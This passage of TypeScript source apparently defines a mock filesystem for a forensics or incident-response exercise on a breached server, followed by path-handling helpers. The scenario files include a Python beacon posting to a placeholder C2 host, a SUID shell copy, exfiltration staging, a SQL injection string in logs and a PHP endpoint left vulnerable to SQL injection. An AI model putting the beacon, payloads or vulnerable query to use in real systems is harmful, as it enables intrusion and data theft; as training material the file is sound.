    { mode: "-rw-------", size: 4096, mtime: "Jan 10 18:34", binary: true },
  ),
  "/root/.ssh_config": file(
    [
      `Host ${LORE.dbHost}`,
      "  User zeta_admin",
      "  IdentityFile /root/.gnupg/id_rsa",
      "  StrictHostKeyChecking no",
      "Host *",
      "  ServerAliveInterval 30",
    ],
    { mode: "-rw-------", mtime: "Jan 13 20:00" },
  ),
  "/root/downloads/chisel_linux_amd64": file(
    [
      "7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00",
      "Go build ID: chisel-linux-amd64-redacted",
      `reverse tunnel default ${LORE.thisBoxIp}:1080 -> ${C2_ADDRESS}`,
    ],
    { mode: "-rwxr-xr-x", size: 4194304, mtime: "Jan 13 20:11", binary: true },
  ),
  "/root/downloads/linpeas.sh": file(
    [
      "#!/bin/bash",
      "# PEASS-ng - LPE and Local Enumeration",
      "echo '[!] Searching for SUID binaries'",
      `echo '[+] Found suspicious shell: ${LORE.suidShellPath}'`,
      "echo '[+] Writable cron target: /etc/crontab'",
    ],
    { mode: "-rwxr-xr-x", size: 4197376, mtime: "Jan 11 09:14" },
  ),
  "/root/downloads/pspy64": file(
    [
      "7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00",
      "pspy - unprivileged Linux process snooping",
    ],
    { mode: "-rwxr-xr-x", size: 5832928, mtime: "Jan 12 14:33", binary: true },
  ),
  "/root/exfil/customer_dump_2025-01-14.sql.enc": file(
    [
      "53 61 6c 74 65 64 5f 5f 7a 65 74 61 2d 70 72 6f",
      `AES-256-CBC encrypted dump. key hint: ${LORE.passphrase}`,
    ],
    { mode: "-rw-------", size: 892401, mtime: "Jan 14 21:47", binary: true },
  ),
  "/root/exfil/financial_q4_2025.xlsx.enc": file(
    [
      "53 61 6c 74 65 64 5f 5f 66 69 6e 2d 71 34 2d 32",
      `AES-256-CBC encrypted workbook. drop: ${C2_ADDRESS}`,
    ],
    { mode: "-rw-------", size: 204800, mtime: "Jan 14 22:03", binary: true },
  ),
  "/root/exfil/zeta_internal_docs.tar.enc": file(
    [
      "53 61 6c 74 65 64 5f 5f 64 6f 63 73 2d 7a 65 74",
      `AES-256-CBC encrypted archive. route: ${EXFIL_STORY.route}`,
    ],
    { mode: "-rw-------", size: 573440, mtime: "Jan 14 22:14", binary: true },
  ),
  "/root/exfil/manifest.json": file(
    [
      "{",
      `  \"host\": \"${LORE.hostname}\",`,
      `  \"source_ip\": \"${LORE.thisBoxIp}\",`,
      `  \"drop_zone\": \"${C2_ADDRESS}\",`,
      `  \"timer\": \"${LORE.timerUtc}\",`,
      '  "files": [',
      ...LORE.exfilFiles.map(
        (name, idx) =>
          `    \"${name}\"${idx === LORE.exfilFiles.length - 1 ? "" : ","}`,
      ),
      "  ]",
      "}",
    ],
    { mode: "-rw-------", mtime: "Jan 14 22:15" },
  ),
  "/root/exfil/checksums.sha256": file(
    [
      "7a21d0aebf15d0978b6f1fd09f8c3b3e5a customer_dump_2025-01-14.sql.enc",
      "9e3ce2ac3a1fd625bc2219d91f912b91f financial_q4_2025.xlsx.enc",
      "13ef2c31b67ac112f5a89ee237a4cb5d zeta_internal_docs.tar.enc",
    ],
    { mode: "-rw-------", mtime: "Jan 14 22:15" },
  ),
  "/root/tools/README.md": file(
    [
      "# Tool cache",
      "Local copies staged before outbound filtering tightened.",
      `Primary target: ${LORE.dbHost}`,
      `C2: ${C2_ADDRESS}`,
    ],
    { mtime: "Jan 11 08:00" },
  ),
  "/root/tools/nmap-7.94/README": file(
    ["Nmap 7.94 source tree", `Last scan target: ${LORE.networkCidr}`],
    { mtime: "Jan 11 07:44" },
  ),
  "/root/tools/nmap-7.94/nmap": file(
    [
      "7f 45 4c 46 02 01 01 00 03 00 3e 00 01 00 00 00",
      "Nmap 7.94 static build",
    ],
    { mode: "-rwxr-xr-x", size: 2979840, mtime: "Jan 11 07:44", binary: true },
  ),
  "/root/tools/responder/Responder.conf": file(
    [
      "[Responder Core]",
      "SMB = On",
      "HTTP = On",
      "LDAP = Off",
      `AnalyzeMode = ${LORE.thisBoxIp}`,
    ],
    { mtime: "Jan 11 07:51" },
  ),
  "/root/tools/responder/Responder.py": file(
    [
      "#!/usr/bin/env python3",
      "# Responder launcher cached locally",
      "from responder.core import main",
      "main()",
    ],
    { mode: "-rwxr-xr-x", mtime: "Jan 11 07:51" },
  ),
  "/root/tools/sqlmap/session.sqlite": file(
    [
      "53 51 4c 69 74 65 20 66 6f 72 6d 61 74 20 33 00",
      `target=${LORE.dbHost}${LORE.reportEndpoint}?report_id=1`,
      `vector=${LORE.sqlVector}`,
      "dbms=MySQL 8.0.31",
    ],
    { mode: "-rw-------", size: 65536, mtime: "Jan 11 07:58", binary: true },
  ),

  "/tmp/.b": file(
    [
      "#!/usr/bin/env python3",
      "import time",
      "import requests",
      `C2 = \"http://${C2_ADDRESS}/api/beacon\"`,
      `HOST = \"${LORE.hostname}\"`,
      "while True:",
      "    requests.post(C2, json={'host': HOST, 'status': 'alive'}, timeout=3)",
      "    time.sleep(300)",
    ],
    { mode: "-rwxr-xr-x", mtime: "Jan 15 00:01" },
  ),
  "/tmp/.bash": file(
    [
      "7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00",
      "GNU bash SUID copy. Run with -p to preserve effective uid.",
    ],
    { mode: "-rwsr-xr-x", size: 1265648, mtime: "Jan 14 23:58", binary: true },
  ),
  "/tmp/.env": file(
    [
      `C2_HOST=${LORE.c2Host}`,
      `C2_PORT=${LORE.c2Port}`,
      `C2_KEY=${LORE.passphrase}`,
      `EXFIL_TARGET=${LORE.dbHost}`,
      "BEACON_INTERVAL=300",
    ],
    { mtime: "Jan 15 00:01" },
  ),
  "/tmp/.out": file(
    [
      "linpeas report truncated",
      `[+] Hostname: ${LORE.hostname}`,
      `[+] Internal IP: ${LORE.thisBoxIp}`,
      `[+] SUID shell: ${LORE.suidShellPath}`,
      "[+] Cron writable by root only",
    ],
    { mtime: "Jan 15 00:04" },
  ),
  "/tmp/.lp": file(
    [
      "#!/bin/bash",
      "# transient linpeas copy",
      "echo '[+] kernel: 6.1.0-zeta-hardened'",
      "echo '[+] writable temp: /tmp'",
      `echo '[+] suspicious beacon: ${LORE.beaconPath}'`,
    ],
    { mode: "-rwxr-xr-x", mtime: "Jan 15 00:02" },
  ),
  "/tmp/.stage.pid": file(["1024"], {
    mode: "-rw-------",
    mtime: "Jan 15 04:00",
  }),
  "/tmp/nginx-cache-7f3a": file(
    [
      "POST cache body recovered",
      `destination=http://${C2_ADDRESS}/api/drop`,
      "content-type=application/octet-stream",
      "bytes=1701642",
    ],
    {
      mode: "-rw-------",
      owner: LORE.webUser,
      group: LORE.webUser,
      mtime: "Jan 15 03:47",
    },
  ),
  "/tmp/zeta-www.tgz": file(
    [
      "1f 8b 08 00 52 46 a6 65 00 03 ed bd 6b 73 1b 47",
      "gzip archive: /var/www/html /etc/nginx",
    ],
    { mode: "-rw-------", size: 1701642, mtime: "Jan 15 03:48", binary: true },
  ),
  "/tmp/dump.sql.deleted": file(
    [
      "-- deleted inode recovered from journal",
      "CREATE TABLE customers (...);",
      "INSERT INTO customers VALUES ('redacted');",
    ],
    { mode: "-rw-------", mtime: "Jan 14 21:47" },
  ),
  "/tmp/heartbeat.lock": file(
    [`pid=1024`, `c2=${C2_ADDRESS}`, `next=${LORE.timerUtc}`],
    { mtime: "Jan 15 04:00" },
  ),

  "/usr/bin/curl": file(
    [
      "7f 45 4c 46 02 01 01 00 03 00 3e 00 01 00 00 00",
      "curl 7.81.0 OpenSSL zlib brotli",
    ],
    {
      mode: "-rwxr-xr-x",
      size: 280800,
      mtime: "Jan 10 17:00",
      binary: true,
    },
  ),
  "/usr/bin/grep": file(
    ["7f 45 4c 46 02 01 01 00 03 00 3e 00 01 00 00 00", "GNU grep 3.7"],
    {
      mode: "-rwxr-xr-x",
      size: 203152,
      mtime: "Jan 10 17:00",
      binary: true,
    },
  ),
  "/usr/bin/journalctl": file(
    [
      "7f 45 4c 46 02 01 01 00 03 00 3e 00 01 00 00 00",
      "systemd journalctl 249",
    ],
    {
      mode: "-rwxr-xr-x",
      size: 842144,
      mtime: "Jan 10 17:00",
      binary: true,
    },
  ),
  "/usr/bin/python3": file(
    ["7f 45 4c 46 02 01 01 00 03 00 3e 00 01 00 00 00", "Python 3.11.6"],
    {
      mode: "-rwxr-xr-x",
      size: 6849280,
      mtime: "Jan 10 17:00",
      binary: true,
    },
  ),
  "/usr/bin/sha256sum": file(
    [
      "7f 45 4c 46 02 01 01 00 03 00 3e 00 01 00 00 00",
      "GNU coreutils sha256sum",
    ],
    {
      mode: "-rwxr-xr-x",
      size: 60304,
      mtime: "Jan 10 17:00",
      binary: true,
    },
  ),
  "/usr/local/bin/zeta-healthcheck": file(
    [
      "#!/bin/sh",
      `curl -fsS http://${LORE.hostname}/api/v2/health >/dev/null || exit 2`,
      "systemctl is-active nginx >/dev/null || exit 2",
    ],
    { mode: "-rwxr-xr-x", mtime: "Jan 11 08:00" },
  ),
  "/var/log/auth.log": file(
    [
      `Jan 15 03:11:02 ${LORE.hostname} sshd[901]: Failed password for invalid user oracle from 45.142.122.91 port 51140 ssh2`,
      `Jan 15 03:12:18 ${LORE.hostname} sshd[906]: Failed password for root from 45.142.122.91 port 51172 ssh2`,
      `Jan 15 03:21:44 ${LORE.hostname} sshd[941]: Accepted publickey for ${LORE.primaryUser} from 10.0.0.44 port 60214 ssh2`,
      `Jan 15 03:39:07 ${LORE.hostname} sshd[1011]: Invalid user deploy from ${LORE.torOperatorIp} port 39012`,
      `Jan 15 03:39:09 ${LORE.hostname} sshd[1011]: Failed publickey for invalid user deploy from ${LORE.torOperatorIp} port 39012 ssh2`,
      `Jan 15 03:58:57 ${LORE.hostname} sshd[312]: Connection from ${LORE.torOperatorIp} port 39201 on ${LORE.thisBoxIp} port 22`,
      `Jan 15 03:59:41 ${LORE.hostname} sshd[312]: Accepted publickey for root from ${LORE.torOperatorIp} port 39201 ssh2`,
      `Jan 15 03:59:42 ${LORE.hostname} sshd[312]: pam_unix(sshd:session): session opened for user root(uid=0)`,
      `Jan 15 04:00:00 ${LORE.hostname} CRON[2049]: pam_unix(cron:session): session opened for user root(uid=0)`,
      `Jan 15 04:00:01 ${LORE.hostname} sudo: ${LORE.primaryUser} : command not allowed ; TTY=pts/1 ; PWD=/home/${LORE.primaryUser} ; USER=root ; COMMAND=/usr/bin/journalctl`,
      `Jan 15 04:00:05 ${LORE.hostname} sshd[312]: subsystem request for sftp by user root`,
    ],
    { mode: "-rw-r-----", group: "adm", size: 122880, mtime: "Jan 15 04:00" },
  ),
  "/var/log/kern.log": file(
    [
      `Jan 15 03:58:58 ${LORE.hostname} kernel: audit: type=1100 op=PAM:authentication acct="root" exe="/usr/sbin/sshd" hostname=${LORE.torOperatorIp}`,
      `Jan 15 04:00:00 ${LORE.hostname} kernel: audit: type=1400 apparmor=DENIED profile=/usr/bin/python3 name=${LORE.envPath}`,
      `Jan 15 04:00:02 ${LORE.hostname} kernel: OUTBOUND tcp ${LORE.thisBoxIp}:54231 -> ${C2_ADDRESS}`,
      `Jan 15 04:00:04 ${LORE.hostname} kernel: nft drop candidate accepted uid=0 mark=0x0 dst=${LORE.c2Host}`,
    ],
    { mode: "-rw-r-----", group: "adm", size: 40960, mtime: "Jan 15 04:00" },
  ),
  "/var/log/syslog": file(
    [
      `Jan 15 03:30:01 ${LORE.hostname} CRON[812]: (root) CMD (/usr/local/bin/zeta-healthcheck)`,
      `Jan 15 03:44:10 ${LORE.hostname} nginx[419]: upstream timed out while reading response header from upstream, client: ${LORE.thisBoxIp}, request: "GET ${LORE.reportEndpoint}?report_id=1' OR '1'='1' -- HTTP/1.1"`,
      `Jan 15 03:58:59 ${LORE.hostname} systemd[1]: Started Apache httpd server.`,
      `Jan 15 03:59:00 ${LORE.hostname} systemd[1]: Started nginx - high performance web server.`,
      `Jan 15 04:00:00 ${LORE.hostname} CRON[2050]: (${LORE.currentUser}) CMD (python3 ${LORE.beaconPath} >/dev/null 2>&1)`,
      `Jan 15 04:00:04 ${LORE.hostname} beacon[1024]: POST http://${C2_ADDRESS}/api/beacon 200`,
      `Jan 15 04:00:06 ${LORE.hostname} systemd[1]: Reloading OpenSSH server requested by uid=0.`,
    ],
    { mode: "-rw-r-----", group: "adm", size: 204800, mtime: "Jan 15 04:00" },
  ),
  "/var/log/wtmp": file([""], {
    mode: "-rw-r--r--",
    owner: "root",
    group: "utmp",
    size: 0,
    mtime: "Jan 15 03:59",
    binary: true,
  }),
  "/var/log/apache2/access.log": file(
    [
      `${LORE.thisBoxIp} - - [15/Jan/2026:03:44:10 +0000] \"GET ${LORE.reportEndpoint}?report_id=1%27%20OR%20%271%27%3D%271%27%20-- HTTP/1.1\" 500 921`,
      `${LORE.thisBoxIp} - - [15/Jan/2026:03:45:22 +0000] \"POST /api/v2/export HTTP/1.1\" 200 2048`,
    ],
    {
      mode: "-rw-r-----",
      owner: "root",
      group: "adm",
      size: 98304,
      mtime: "Jan 15 04:00",
    },
  ),
  "/var/log/nginx/access.log": file(
    [
      `10.0.0.44 - ${LORE.primaryUser} [15/Jan/2026:03:21:59 +0000] "GET / HTTP/1.1" 200 612 "-" "curl/7.81.0"`,
      `${LORE.thisBoxIp} - - [15/Jan/2026:03:44:10 +0000] "GET ${LORE.reportEndpoint}?report_id=1%27%20OR%20%271%27%3D%271%27%20-- HTTP/1.1" 500 921 "-" "sqlmap/1.7"`,
      `${LORE.thisBoxIp} - - [15/Jan/2026:03:45:22 +0000] "POST /api/v2/export HTTP/1.1" 200 2048 "-" "python-requests/2.31"`,
      `${LORE.thisBoxIp} - - [15/Jan/2026:03:48:09 +0000] "POST http://${C2_ADDRESS}/api/drop HTTP/1.1" 200 48 "-" "curl/7.81.0"`,
      `${LORE.torOperatorIp} - - [15/Jan/2026:03:59:49 +0000] "GET /server-status HTTP/1.1" 403 162 "-" "Mozilla/5.0"`,
    ],
    {
      mode: "-rw-r-----",
      owner: "root",
      group: "adm",
      size: 126976,
      mtime: "Jan 15 04:00",
    },
  ),
  "/var/log/nginx/error.log": file(
    [
      `2026/01/15 03:44:10 [error] 419#419: *204 upstream timed out while reading response header from upstream, client: ${LORE.thisBoxIp}, server: ${LORE.hostname}`,
      `2026/01/15 03:59:49 [warn] 419#419: *241 access forbidden by rule, client: ${LORE.torOperatorIp}, server: ${LORE.hostname}, request: "GET /server-status HTTP/1.1"`,
    ],
    {
      mode: "-rw-r-----",
      owner: "root",
      group: "adm",
      size: 28672,
      mtime: "Jan 15 04:00",
    },
  ),
  "/var/log/mysql/error.log": file(
    [
      `2026-01-15T03:44:11.223Z 811 Query Access denied for user '${LORE.primaryUser}'@'${LORE.thisBoxIp}'`,
      "2026-01-15T03:46:02.100Z 812 Query SELECT * FROM financial_records",
    ],
    {
      mode: "-rw-r-----",
      owner: "mysql",
      group: "adm",
      size: 32768,
      mtime: "Jan 15 03:58",
    },
  ),
  "/var/mail/root": file(
    [
      `From audit@${LORE.domain} Jan 15 04:00:00 2026`,
      `Subject: outbound anomaly on ${LORE.hostname}`,
      `Detected ${LORE.thisBoxIp} -> ${C2_ADDRESS}. Investigation required.`,
    ],
    { mode: "-rw-------", mtime: "Jan 15 04:00" },
  ),
  "/var/backups/passwd.bak": file(
    [
      "root:x:0:0:root:/root:/bin/bash",
      `${LORE.primaryUser}:x:1001:1001:Zeta Admin:/home/${LORE.primaryUser}:/bin/bash`,
      "forensics:x:1002:1002:IR Breakglass:/home/forensics:/usr/sbin/nologin",
    ],
    { mode: "-rw-------", mtime: "Jan 15 03:30" },
  ),
  "/var/backups/shadow.bak": file(
    [
      "root:$y$j9T$zeta$REDACTED:20468:0:99999:7:::",
      `${LORE.primaryUser}:$y$j9T$admin$REDACTED:20466:0:99999:7:::`,
      "forensics:!:20467:0:99999:7:::",
    ],
    { mode: "-rw-------", group: "shadow", mtime: "Jan 15 03:30" },
  ),
  "/var/www/html/index.php": file(
    ["<?php", "echo 'ZetaCorp internal reporting portal';", "?>"],
    { owner: LORE.webUser, group: LORE.webUser, mtime: "Jan 12 22:00" },
  ),
  "/var/www/html/config.php": file(
    [
      "<?php",
      `$db_host = '${LORE.dbHost}';`,
      `$db_user = '${LORE.primaryUser}';`,
      "$db_pass = getenv('ZETA_DB_PASSWORD');",
      "?>",
    ],
    {
      mode: "-rw-r-----",
      owner: LORE.webUser,
      group: LORE.webUser,
      mtime: "Jan 12 22:00",
    },
  ),
  "/var/www/html/robots.txt": file(
    ["User-agent: *", "Disallow: /api/", "Disallow: /backups/"],
    { owner: LORE.webUser, group: LORE.webUser, mtime: "Jan 12 22:00" },
  ),
  "/var/www/html/api/reports.php": file(
    [
      "<?php",
      "// legacy report endpoint - parameterized query migration incomplete",
      "$report_id = $_GET['report_id'];",
      "$sql = \"SELECT * FROM reports WHERE report_id = '$report_id'\";",
      "?>",
    ],
    { owner: LORE.webUser, group: LORE.webUser, mtime: "Jan 12 22:00" },
  ),
};

export const normalizeAbsolute = (path: string): string => {
  const parts: string[] = [];
  for (const segment of path.split("/")) {
    if (!segment || segment === ".") continue;
    if (segment === "..") parts.pop();
    else parts.push(segment);
  }
  return `/${parts.join("/")}`.replace(/\/$/, "") || "/";
};

export const resolvePath = (
  input = "",
  cwd = HOME_PATH,
  home = HOME_PATH,
): string => {
  const raw = input.trim();
  if (!raw || raw === ".") return normalizeAbsolute(cwd);
  if (raw === "~") return home;
  if (raw.startsWith("~/")) return normalizeAbsolute(`${home}/${raw.slice(2)}`);
  if (raw.startsWith("/")) return normalizeAbsolute(raw);
  return normalizeAbsolute(`${cwd}/${raw}`);
};

export const displayPath = (path: string, home = HOME_PATH): string => {
  const normalized = normalizeAbsolute(path);
  if (normalized === home) return "~";
  if (normalized.startsWith(`${home}/`))
    return `~/${normalized.slice(home.length + 1)}`;
  return normalized;
};

export const basename = (path: string): string => {
  const normalized = normalizeAbsolute(path);
  return normalized === "/" ? "/" : (normalized.split("/").pop() ?? normalized);
};

export const dirname = (path: string): string => {
  const normalized = normalizeAbsolute(path);
  if (normalized === "/") return "/";
  const idx = normalized.lastIndexOf("/");
  return idx <= 0 ? "/" : normalized.slice(0, idx);
};

export const getNode = (
  path: string,
  fs: FileSystem = FILESYSTEM,
): FsNode | undefined => fs[normalizeAbsolute(path)];
export const isDirectory = (
  path: string,
  fs: FileSystem = FILESYSTEM,
): boolean => getNode(path, fs)?.type === "directory";
export const isFile = (path: string, fs: FileSystem = FILESYSTEM): boolean =>
  getNode(path, fs)?.type === "file";

export const getDirectoryEntries = (
  path: string,
  includeHidden = false,
  fs: FileSystem = FILESYSTEM,
): DirectoryEntry[] => {
  const normalized = normalizeAbsolute(path);
  if (!isDirectory(normalized, fs)) return [];
  return Object.entries(fs)
    .filter(
      ([childPath]) =>
        childPath !== normalized && dirname(childPath) === normalized,
    )
    .map(([childPath, node]) => ({
      name: basename(childPath),
      path: childPath,
      node,
    }))
    .filter((entry) => includeHidden || !entry.name.startsWith("."))
    .sort((a, b) => a.name.localeCompare(b.name));
};

export const readFile = (
  path: string,
  fs: FileSystem = FILESYSTEM,
): string[] | undefined => {
  const node = getNode(path, fs);
  if (!node || node.type !== "file") return undefined;
  return node.content ?? [];
};

export const writeFile = (
  path: string,
  content: string[],
  fs: FileSystem = FILESYSTEM,
  metadata: Partial<Pick<FsNode, "mode" | "owner" | "group" | "mtime">> = {},
): void => {
  const normalized = normalizeAbsolute(path);
  const existing = getNode(normalized, fs);
  fs[normalized] = {
    type: "file",
    mode: metadata.mode ?? (existing?.type === "file" ? existing.mode : "-rw-r--r--"),
    owner: metadata.owner ?? existing?.owner ?? "root",
    group: metadata.group ?? existing?.group ?? "root",
    mtime: metadata.mtime ?? "Jan 15 04:01",
    size: content.join("\n").length,
    content,
    binary: false,
  };
};

export const makeDirectory = (
  path: string,
  fs: FileSystem = FILESYSTEM,
  metadata: Partial<Pick<FsNode, "mode" | "owner" | "group" | "mtime">> = {},
): void => {
  fs[normalizeAbsolute(path)] = {
    type: "directory",
    mode: metadata.mode ?? "drwxr-xr-x",
    owner: metadata.owner ?? "root",
    group: metadata.group ?? "root",
    mtime: metadata.mtime ?? "Jan 15 04:01",
  };
};

export const removePath = (
  path: string,
  recursive = false,
  fs: FileSystem = FILESYSTEM,
): void => {
  const normalized = normalizeAbsolute(path);
  const node = getNode(normalized, fs);
  if (!node) return;
  if (node.type === "directory" && recursive) {
    Object.keys(fs)
      .filter((childPath) => childPath === normalized || childPath.startsWith(`${normalized}/`))
      .forEach((childPath) => {
        delete fs[childPath];
      });
    return;
  }
  delete fs[normalized];
};

export const copyPath = (
  source: string,
  destination: string,
  fs: FileSystem = FILESYSTEM,
): void => {
  const normalizedSource = normalizeAbsolute(source);
  const normalizedDestination = normalizeAbsolute(destination);
  const node = getNode(normalizedSource, fs);
  if (!node) return;
  if (node.type === "file") {
    fs[normalizedDestination] = JSON.parse(JSON.stringify(node)) as FsNode;
    return;
  }
  Object.entries(fs)
    .filter(([path]) => path === normalizedSource || path.startsWith(`${normalizedSource}/`))
    .forEach(([path, child]) => {
      const suffix = path.slice(normalizedSource.length);
      fs[normalizeAbsolute(`${normalizedDestination}${suffix}`)] = JSON.parse(
        JSON.stringify(child),
      ) as FsNode;
    });
};

export const movePath = (
  source: string,
  destination: string,
  fs: FileSystem = FILESYSTEM,
): void => {
  copyPath(source, destination, fs);
  removePath(source, true, fs);
};

export const updateNodeMetadata = (
  path: string,
  metadata: Partial<Pick<FsNode, "mode" | "owner" | "group" | "mtime">>,
  fs: FileSystem = FILESYSTEM,
): void => {
  const node = getNode(path, fs);
  if (!node) return;
  Object.assign(node, metadata);
};

export const formatLongEntry = (entry: DirectoryEntry): string => {
  const { node, name } = entry;
  const links = node.type === "directory" ? 2 : 1;
  const size = String(node.size ?? 4096).padStart(8, " ");
  return `${node.mode} ${String(links).padStart(2, " ")} ${node.owner.padEnd(8, " ")} ${node.group.padEnd(8, " ")} ${size} ${node.mtime} ${name}`;
};

export const listDirectory = (
  path: string,
  options: { all?: boolean; long?: boolean } = {},
  fs: FileSystem = FILESYSTEM,
): string[] => {
  const node = getNode(path, fs);
  if (!node) return [];
  if (node.type === "file") {
    const entry = { name: basename(path), path, node };
    return options.long ? [formatLongEntry(entry)] : [entry.name];
  }
  const normalized = normalizeAbsolute(path);
  const realEntries = getDirectoryEntries(normalized, Boolean(options.all), fs);
  const entries = options.all
    ? [
        { name: ".", path: normalized, node },
        {
          name: "..",
          path: dirname(normalized),
          node: getNode(dirname(normalized), fs) ?? node,
        },
        ...realEntries,
      ]
    : realEntries;
  if (options.long) {
    const blocks = entries.reduce(
      (sum, entry) =>
        sum + Math.max(4, Math.ceil((entry.node.size ?? 4096) / 1024)),
      0,
    );
    return [`total ${blocks}`, ...entries.map(formatLongEntry)];
  }
  return entries.length ? [entries.map((entry) => entry.name).join("  ")] : [];
};

export const allPaths = (fs: FileSystem = FILESYSTEM): string[] =>
  Object.keys(fs).sort();
